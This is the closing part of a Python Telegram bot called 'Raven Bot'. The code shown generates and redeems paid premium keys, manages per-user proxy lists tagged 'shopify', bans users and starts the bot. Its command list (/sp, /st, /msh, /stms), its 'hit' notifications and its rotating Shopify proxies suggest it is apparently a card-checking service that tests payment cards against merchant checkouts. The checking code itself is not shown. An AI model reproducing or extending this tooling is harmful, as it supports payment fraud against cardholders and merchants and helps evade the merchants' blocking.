    m = re.match(r'^(\d+(?:\.\d+)?)\s*([a-zA-Z]+)$', tail)
    if not m and len(cleaned_args) >= 2:
        m = re.match(r'^(\d+(?:\.\d+)?)\s+([a-zA-Z]+)$', f"{cleaned_args[0]} {cleaned_args[1]}")

    if m:
        val = float(m.group(1))
        unit = m.group(2).lower()
        clean_num = int(val) if val.is_integer() else val
        if unit.startswith('min') or unit == 'm':
            duration_hours = val / 60.0
            span_label = f"{clean_num} Min"
        elif unit.startswith('hour') or unit.startswith('hr') or unit == 'h':
            duration_hours = val
            span_label = f"{clean_num} Hour" if val == 1 else f"{clean_num} Hours"
        elif unit.startswith('day') or unit == 'd':
            duration_hours = val * 24.0
            span_label = f"{clean_num} Day" if val == 1 else f"{clean_num} Days"
    return duration_hours, span_label

@bot.on(events.NewMessage(pattern=r'^/key\b'))
async def key_command(event):
    uid = resolve_actor_id(event)
    if not is_admin(uid): return
    a = event.message.text.split()
    if len(a) < 3:
        await event.reply(premium_emoji(
            "❌ <b>Usage:</b> <code>/key amount plan [time] [unit]</code>\n\n"
            "<b>Plans:</b> Core, Elite, Root\n"
            "<b>Units:</b> min, hour, day (default: 30 day)\n\n"
            "<b>Examples:</b>\n"
            "<code>/key 1 core for 3 hour</code>\n"
            "<code>/key 4 Elite for 1 day</code>\n"
            "<code>/key 1 root for 30 min</code>\n"
            "<code>/key 1 Core</code>"
        ), parse_mode='html')
        return
    try:
        amount = int(a[1])
    except Exception:
        await event.reply(premium_emoji("❌ Amount must be a number."), parse_mode='html')
        return

    plan = a[2].strip().capitalize()
    if plan not in VALID_PLANS:
        await event.reply(premium_emoji(f"❌ Invalid plan. Use: {', '.join(VALID_PLANS)}"), parse_mode='html')
        return
    if amount < 1 or amount > 50:
        await event.reply(premium_emoji("❌ Amount must be 1-50."), parse_mode='html')
        return

    duration_hours, span_label = parse_key_duration(a[3:])

    async with KEY_LOCK:
        kd = load_json_file(KEYS_FILE, {}); keys = []
        for _ in range(amount):
            k = "BARK-" + generate_key(12)
            while k in kd: k = "BARK-" + generate_key(12)
            kd[k] = {
                'plan': plan,
                'hours': duration_hours,
                'span': span_label,
                'created_by': uid,
                'created_at': datetime.now().isoformat(),
                'used_by': None,
                'used_count': 0
            }
            keys.append(k)
        save_json_file(KEYS_FILE, kd)

    keys_txt = "\n".join([f"<code>{_escape(k)}</code>" for k in keys])
    await event.reply(premium_emoji(
        f"{BOT_ICON} <b>Keys Generated 🔑</b>\n"
        f"────────────\n"
        f"<b>Amount ➳</b> {amount}\n"
        f"<b>Plan ➳</b> {_escape(plan)}\n"
        f"<b>Duration ➳</b> {_escape(span_label)}\n"
        f"────────────\n"
        f"{keys_txt}\n"
        f"────────────\n"
        f"<b>Redeem ➳</b> <code>/redeem KEY</code>"
    ), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/redeem\b'))
async def redeem_command(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    a = event.message.text.split()
    if len(a) < 2: await event.reply(premium_emoji("<code>/redeem KEY</code>"), parse_mode='html'); return
    key = a[1].strip().upper()

    async with KEY_LOCK:
        kd = load_json_file(KEYS_FILE, {})
        if key not in kd:
            await event.reply(premium_emoji("❌ Invalid key!"), parse_mode='html')
            return
        if kd[key].get('used_by') is not None or kd[key].get('used_count', 0) > 0:
            await event.reply(premium_emoji("❌ Key already used!"), parse_mode='html')
            return

        plan = kd[key].get('plan', 'Core')
        hours = float(kd[key].get('hours', kd[key].get('days', 30) * 24))
        span_label = kd[key].get('span', f"{kd[key].get('days', 30)} Days")

        kd[key]['used_by'] = uid
        kd[key]['used_count'] = kd[key].get('used_count', 0) + 1
        kd[key]['used_at'] = datetime.now().isoformat()
        save_json_file(KEYS_FILE, kd)

        async with JSON_LOCK:
            set_user_plan(uid, plan, hours)
            if plan == "Root":
                set_credits(uid, 999999999)
            if str(uid) not in load_premium_users():
                with open(PREMIUM_FILE, 'a', encoding='utf-8') as f: f.write(f"{uid}\n")

    await event.reply(premium_emoji(f"{BOT_ICON} <b>Premium Activated ⭐</b>\n────────────\nPlan: <b>{_escape(plan)}</b>\nDuration: <b>{_escape(span_label)}</b>\nUse /info to see your new expiry."), parse_mode='html')
    await send_key_redeem_hit(uid, plan, span_label)

@bot.on(events.NewMessage(pattern=r'^/addpxy\b'))
async def add_proxy_shopify(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    lines = event.message.text.split('\n')
    if len(lines) < 2: await event.reply(premium_emoji("Usage:\n<code>/addpxy\nip:port:user:pass</code>"), parse_mode='html'); return

    new_proxies = [l.strip() for l in lines[1:] if l.strip()]
    cur_proxies = load_user_proxies(uid, "shopify")

    if not is_admin(uid) and len(cur_proxies) >= MAX_USER_PROXIES:
        await event.reply(premium_emoji(f"🚫 <b>Proxy Limit Reached!</b>\n────────────\nYou can save maximum <b>{MAX_USER_PROXIES} proxies</b>.\nRemove dead ones using /proxychk first."), parse_mode='html')
        return

    added = []
    dead = 0
    limit_skipped = 0
    msg = await event.reply(premium_emoji("⏳ <b>Checking Proxies... Please wait.</b>"), parse_mode='html')

    for p in new_proxies:
        if p in cur_proxies or p in added:
            continue
        if not is_admin(uid) and (len(cur_proxies) + len(added)) >= MAX_USER_PROXIES:
            limit_skipped += 1
            continue
        is_live = await check_proxy_live(p)
        if is_live:
            added.append(p)
            DEAD_PROXIES_SET.discard(p)
            BAD_PROXY_STRIKES.pop(p, None)
        else:
            dead += 1

    cur_proxies.extend(added)
    save_user_proxies(uid, cur_proxies, "shopify")

    limit_note = f"\n⚠️ <b>Skipped (Limit {MAX_USER_PROXIES}) ➳</b> {limit_skipped}" if limit_skipped > 0 else ""
    max_label = "∞ Unlimited" if is_admin(uid) else str(MAX_USER_PROXIES)

    await msg.edit(premium_emoji(f"✅ <b>Proxy Add Complete!</b>\n────────────\n🟢 <b>Added Live ➳</b> {len(added)}\n🔴 <b>Rejected Dead ➳</b> {dead}{limit_note}\n📦 <b>Total Saved ➳</b> {len(cur_proxies)} / {max_label}"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/proxychk\b'))
async def check_proxy_shopify(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return

    ps = load_user_proxies(uid, "shopify")
    if not ps:
        await event.reply(premium_emoji("❌ No proxies to check. Add with /addpxy"), parse_mode='html')
        return

    msg = await event.reply(premium_emoji(f"⏳ <b>Checking {len(ps)} Proxies...</b>\n<i>Please wait, this may take a while.</i>"), parse_mode='html')

    live_proxies = []
    dead_count = 0

    for p in ps:
        is_live = await check_proxy_live(p)
        if is_live:
            live_proxies.append(p)
            DEAD_PROXIES_SET.discard(p)
            BAD_PROXY_STRIKES.pop(p, None)
        else:
            dead_count += 1
            DEAD_PROXIES_SET.add(p)

    save_user_proxies(uid, live_proxies, "shopify")

    await msg.edit(premium_emoji(f"✅ <b>Proxy Check Complete!</b>\n────────────\n📊 <b>Total Checked ➳</b> {len(ps)}\n🟢 <b>Live Working ➳</b> {len(live_proxies)}\n🔴 <b>Dead Removed ➳</b> {dead_count}\n────────────\n<i>Dead proxies have been removed from your list.</i>"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/getpxy\b'))
async def get_proxy_shopify(event):
    uid = resolve_actor_id(event); ps = load_user_proxies(uid, "shopify")
    if not ps: await event.reply(premium_emoji("No proxies. Add with /addpxy"), parse_mode='html'); return
    max_label = "∞" if is_admin(uid) else str(MAX_USER_PROXIES)
    txt = "\n".join([f"{i+1}. <code>{_escape(p)}</code>" for i, p in enumerate(ps[:50])])
    await event.reply(premium_emoji(f"<b>Your Proxies ({len(ps)}/{max_label}):</b>\n\n{txt}"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/bot\s+(on|off)$'))
async def bot_toggle_command(event):
    if not is_admin(resolve_actor_id(event)): return
    s = event.message.text.split()[1].lower()
    async with JSON_LOCK:
        set_bot_status(s)
    await event.reply(premium_emoji(f"{'🟢' if s=='on' else '🔴'} <b>Bot {s.upper()}</b>"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/ban\s+'))
async def ban_command(event):
    if not is_admin(resolve_actor_id(event)): return
    a = event.message.text.split()
    if len(a) < 2: return
    t = a[1].strip()
    if t in load_banned(): await event.reply(premium_emoji("Already banned."), parse_mode='html'); return
    async with JSON_LOCK:
        with open(BANNED_FILE, 'a', encoding='utf-8') as f: f.write(f"{t}\n")
    await event.reply(premium_emoji(f"🚫 <b>{_escape(t)} banned!</b>"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/unban\s+'))
async def unban_command(event):
    if not is_admin(resolve_actor_id(event)): return
    a = event.message.text.split()
    if len(a) < 2: return
    t = a[1].strip(); b = load_banned()
    if t not in b: await event.reply(premium_emoji("Not banned."), parse_mode='html'); return
    async with JSON_LOCK:
        with open(BANNED_FILE, 'w', encoding='utf-8') as f:
            for x in b:
                if x != t: f.write(f"{x}\n")
    await event.reply(premium_emoji(f"✅ <b>{_escape(t)} unbanned!</b>"), parse_mode='html')

async def main():
    global GLOBAL_SESSION, BG_CACHE_TASK
    try:
        GLOBAL_SESSION = aiohttp.ClientSession()
        BG_CACHE_TASK = asyncio.create_task(background_site_cache_worker())
        await bot.start(bot_token=BOT_TOKEN)
    except Exception as e:
        logging.error(f"Bot startup error: {e}")
        print(f"❌ Bot startup error: {e}")
        if GLOBAL_SESSION and not GLOBAL_SESSION.closed:
            try:
                await asyncio.wait_for(GLOBAL_SESSION.close(), timeout=3.0)
            except Exception:
                pass
        return

    try:
        async with JSON_LOCK:
            for a in ADMIN_IDS:
                if str(a) not in load_premium_users():
                    with open(PREMIUM_FILE, 'a', encoding='utf-8') as f: f.write(f"{a}\n")
    except Exception as e:
        logging.warning(f"Admin premium init warning: {e}")

    if os.path.exists(START_BROADCAST_TXT):
        try:
            with open(START_BROADCAST_TXT, "r", encoding="utf-8", errors="ignore") as f:
                startup_msg = f.read().strip()
            if startup_msg:
                asyncio.create_task(broadcast_custom_message_to_users(startup_msg))
            os.remove(START_BROADCAST_TXT)
        except Exception as e:
            logging.warning(f"Startup broadcast warning: {e}")

    print("=" * 50)
    print("✅ Raven Bot STARTED!")
    print("🚀 /start  /help  /info  /plan  /sp  /st  /msh  /stms")
    print("📬 /feedback  |  🔑 /key /redeem  |  📢 /broadcast")
    print("=" * 50)

    try:
        await bot.run_until_disconnected()
    finally:
        if BG_CACHE_TASK:
            BG_CACHE_TASK.cancel()
            try:
                await BG_CACHE_TASK
            except asyncio.CancelledError:
                pass
        if GLOBAL_SESSION and not GLOBAL_SESSION.closed:
            try:
                await asyncio.wait_for(GLOBAL_SESSION.close(), timeout=3.0)
            except Exception:
                pass

if __name__ == "__main__":
    asyncio.run(main())